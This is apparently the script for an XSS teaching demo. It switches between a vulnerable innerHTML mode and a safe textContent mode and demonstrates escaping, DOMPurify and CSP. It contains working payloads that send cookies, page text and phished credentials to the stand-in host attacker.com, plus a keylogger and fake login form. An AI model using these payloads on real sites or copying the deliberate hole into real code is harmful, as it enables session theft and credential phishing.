// ===== Mode (Vulnerable / Safe) — persisted so it survives the reloads CSP triggers =====
function currentMode() {
  return localStorage.getItem("xss-demo-mode") || "vulnerable";
}

function setMode(mode) {
  localStorage.setItem("xss-demo-mode", mode);
  applyModeToUI();
  console.log("Mode switched to " + mode.toUpperCase());
}

function applyModeToUI() {
  const mode = currentMode();
  document.body.classList.toggle("mode-vulnerable", mode === "vulnerable");
  document.body.classList.toggle("mode-safe", mode === "safe");
  document.getElementById("mode-toggle-btn").textContent =
    mode === "vulnerable" ? "VULNERABLE MODE" : "SAFE MODE";

  const innerHTMLLine = "element.innerHTML = userInput;";
  const textContentLine = "element.textContent = userInput;";
  const line = mode === "vulnerable" ? innerHTMLLine : textContentLine;
  document.getElementById("s1-code-line").textContent = line;
  document.getElementById("s2-code-line").textContent = line;
  document.getElementById("s3-code-line").textContent = line;
}

// ===== Shared renderer used by all three scenarios =====
// Vulnerable: innerHTML. Browsers never execute <script> tags inserted via
// innerHTML by spec, so — exactly like jQuery's .html() does under the hood —
// we re-create any script tags so the payload actually runs, like it would
// against a real vulnerable app.
function injectInto(container, raw) {
  if (currentMode() === "vulnerable") {
    container.innerHTML = raw;
    container.querySelectorAll("script").forEach(function (oldScript) {
      const newScript = document.createElement("script");
      newScript.textContent = oldScript.textContent;
      oldScript.replaceWith(newScript);
    });
  } else {
    container.textContent = raw;
    console.log(
      "Blocked: rendered as plain text via textContent — no code executed",
    );
  }
}

// ===== Keylogger (used by Scenario 1's Keylogger payload) =====
function onKeyloggerKey(e) {
  const out = document.getElementById("keylog-output");
  const label =
    e.key === " " ? "[space]" : e.key === "Enter" ? "[enter]" : e.key;
  out.appendChild(document.createTextNode(label));
}

function startKeylogger() {
  document.getElementById("keylogger-panel").classList.remove("hidden");
  document.addEventListener("keydown", onKeyloggerKey);
}

function stopKeylogger() {
  document.removeEventListener("keydown", onKeyloggerKey);
  document.getElementById("keylogger-panel").classList.add("hidden");
  document.getElementById("keylog-output").textContent = "";
  console.log("Keylogger stopped");
}

// ===== Fake login form (used by Scenario 1's Fake Login Form payload) =====
function injectFakeLoginForm() {
  const container = document.getElementById("s1-output");
  const wrap = document.createElement("div");
  wrap.className = "fake-login";
  wrap.innerHTML =
    "<p>This login form was injected by the payload:</p>" +
    '<input type="text" placeholder="Username" class="fake-login-user">' +
    '<input type="password" placeholder="Password" class="fake-login-pass">' +
    '<button type="button" class="fake-login-submit">Log In</button>';
  container.appendChild(wrap);

  wrap
    .querySelector(".fake-login-submit")
    .addEventListener("click", function () {
      const user = wrap.querySelector(".fake-login-user").value;
      const pass = wrap.querySelector(".fake-login-pass").value;
      console.log(
        'Fake login submitted — exfiltrating credentials for "' + user + '"',
      );
      fetch(
        "https://attacker.com/phish?user=" +
          encodeURIComponent(user) +
          "&pass=" +
          encodeURIComponent(pass),
        { mode: "no-cors" },
      )
        .then(function () {
          console.log("Credentials sent to attacker.com");
        })
        .catch(function (err) {
          console.log("Fetch to attacker.com failed: " + err.message);
        });
    });
}

// ===== Scenario 1 payload strings =====
const PAYLOAD_SESSION_HIJACK = `<script>
(function() {
  var cookie = document.cookie || '(no cookies set on this page)';
  console.log('Session Hijack payload executed — stealing document.cookie: ' + cookie);
  fetch('https://attacker.com/steal?cookie=' + encodeURIComponent(cookie))
    .then(function() { console.log('Cookie sent to attacker.com'); })
    .catch(function(err) { console.log('Fetch to attacker.com failed: ' + err.message); });
})();
</script>`;

const PAYLOAD_DOM_READ = `<script>
(function() {
  var data = document.body.innerText.slice(0, 300);
  console.log('DOM Read payload executed — captured ' + data.length + ' chars of page text');
  fetch('https://attacker.com/dom?data=' + encodeURIComponent(data), { mode: 'no-cors' })
    .then(function() { console.log('Page content sent to attacker.com'); })
    .catch(function(err) { console.log('Fetch to attacker.com failed: ' + err.message); });
})();
</script>`;

const PAYLOAD_KEYLOGGER = `<script>
console.log('Keylogger payload executed — every keystroke is now being captured');
startKeylogger();
</script>`;

const PAYLOAD_PHISH = `<script>
console.log('Fake Login Form payload executed — injecting phishing form');
injectFakeLoginForm();
</script>`;

// ===== Scenario 2 payload =====
const PAYLOAD_IMG_COOKIE =
  '<img src="doesnotexist.jpg" onerror="' +
  "console.log('onerror payload executed — stealing document.cookie: ' + document.cookie);" +
  "fetch('https://attacker.com/steal?cookie=' + encodeURIComponent(document.cookie), {mode:'no-cors'})" +
  ".then(function(){console.log('Cookie sent to attacker.com via onerror')})" +
  ".catch(function(e){console.log('Fetch to attacker.com failed: ' + e.message)});" +
  '">';

// ===== Scenario 3 payloads (reflected via ?search=) =====
const PAYLOAD_REFLECTED_ALERT =
  "<img src=x onerror=\"alert('Reflected XSS')\">";
const PAYLOAD_REFLECTED_COOKIE =
  '<img src=x onerror="' +
  "console.log('Reflected XSS payload executed — stealing document.cookie: ' + document.cookie);" +
  "fetch('https://attacker.com/steal?cookie=' + encodeURIComponent(document.cookie), {mode:'no-cors'})" +
  ".then(function(){console.log('Cookie sent to attacker.com via reflected XSS')})" +
  ".catch(function(e){console.log('Fetch to attacker.com failed: ' + e.message)});" +
  '">';

// ===== Mitigation 2: manual escaping =====
function escapeHtml(str) {
  return str.replace(/[<>"'&]/g, function (c) {
    return {
      "<": "&lt;",
      ">": "&gt;",
      '"': "&quot;",
      "'": "&#39;",
      "&": "&amp;",
    }[c];
  });
}

// ===== Init =====
document.addEventListener("DOMContentLoaded", function () {
  applyModeToUI();

  document
    .getElementById("mode-toggle-btn")
    .addEventListener("click", function () {
      setMode(currentMode() === "vulnerable" ? "safe" : "vulnerable");
    });

  // --- Scenario 1 ---
  const s1Output = document.getElementById("s1-output");
  document
    .getElementById("s1-inject-btn")
    .addEventListener("click", function () {
      injectInto(s1Output, document.getElementById("s1-input").value);
    });
  function runS1Payload(payload) {
    document.getElementById("s1-input").value = payload;
    injectInto(s1Output, payload);
  }
  document
    .getElementById("s1-payload-cookie")
    .addEventListener("click", function () {
      runS1Payload(PAYLOAD_SESSION_HIJACK);
    });
  document
    .getElementById("s1-payload-dom")
    .addEventListener("click", function () {
      runS1Payload(PAYLOAD_DOM_READ);
    });
  document
    .getElementById("s1-payload-keylogger")
    .addEventListener("click", function () {
      runS1Payload(PAYLOAD_KEYLOGGER);
    });
  document
    .getElementById("s1-payload-phish")
    .addEventListener("click", function () {
      runS1Payload(PAYLOAD_PHISH);
    });
  document
    .getElementById("keylogger-stop-btn")
    .addEventListener("click", stopKeylogger);

  // --- Scenario 2 ---
  const s2Output = document.getElementById("s2-output");
  document
    .getElementById("s2-inject-btn")
    .addEventListener("click", function () {
      injectInto(s2Output, document.getElementById("s2-input").value);
    });
  document
    .getElementById("s2-payload-cookie")
    .addEventListener("click", function () {
      document.getElementById("s2-input").value = PAYLOAD_IMG_COOKIE;
      injectInto(s2Output, PAYLOAD_IMG_COOKIE);
    });

  // --- Scenario 3 ---
  const s3Output = document.getElementById("s3-output");
  const searchParam = new URLSearchParams(location.search).get("search");
  if (searchParam) {
    injectInto(s3Output, searchParam);
  } else {
    s3Output.textContent = "(no ?search= parameter in the URL yet)";
  }
  document.getElementById("s3-link-alert").href =
    "?search=" + encodeURIComponent(PAYLOAD_REFLECTED_ALERT);
  document.getElementById("s3-link-cookie").href =
    "?search=" + encodeURIComponent(PAYLOAD_REFLECTED_COOKIE);

  // --- Mitigation 2 mini demo ---
  document
    .getElementById("m2-escape-btn")
    .addEventListener("click", function () {
      const escaped = escapeHtml(document.getElementById("m2-input").value);
      document.getElementById("m2-escaped-source").textContent = escaped;
      document.getElementById("m2-output").innerHTML = escaped;
      console.log(
        "Mitigation 2: input escaped before rendering — payload neutralised",
      );
    });

  // --- Mitigation 5 mini demo (real DOMPurify, loaded via CDN) ---
  document
    .getElementById("m5-sanitize-btn")
    .addEventListener("click", function () {
      const clean = DOMPurify.sanitize(
        document.getElementById("m5-input").value,
      );
      document.getElementById("m5-output").innerHTML = clean;
      console.log(
        "Mitigation 5: DOMPurify stripped dangerous tags/attributes before rendering",
      );
    });

  // --- Mitigation 6: CSP ---
  function showCsp(data) {
    document.getElementById("csp-current").textContent =
      data.headerName + ": " + data.headerValue;
  }
  function setCspMode(mode) {
    fetch("/csp-mode?mode=" + mode)
      .then(function (res) {
        return res.json();
      })
      .then(function (data) {
        showCsp(data);
        console.log(
          'CSP mode set to "' +
            data.mode +
            '" — reloading in 1s to apply the new header...',
        );
        setTimeout(function () {
          location.reload();
        }, 1000);
      });
  }
  document
    .getElementById("csp-weak-btn")
    .addEventListener("click", function () {
      setCspMode("weak");
    });
  document
    .getElementById("csp-strong-btn")
    .addEventListener("click", function () {
      setCspMode("strong");
    });
  document
    .getElementById("csp-reportonly-btn")
    .addEventListener("click", function () {
      setCspMode("report-only");
    });

  // fetch('/csp-mode').then(function(res) { return res.json(); }).then(showCsp);
});
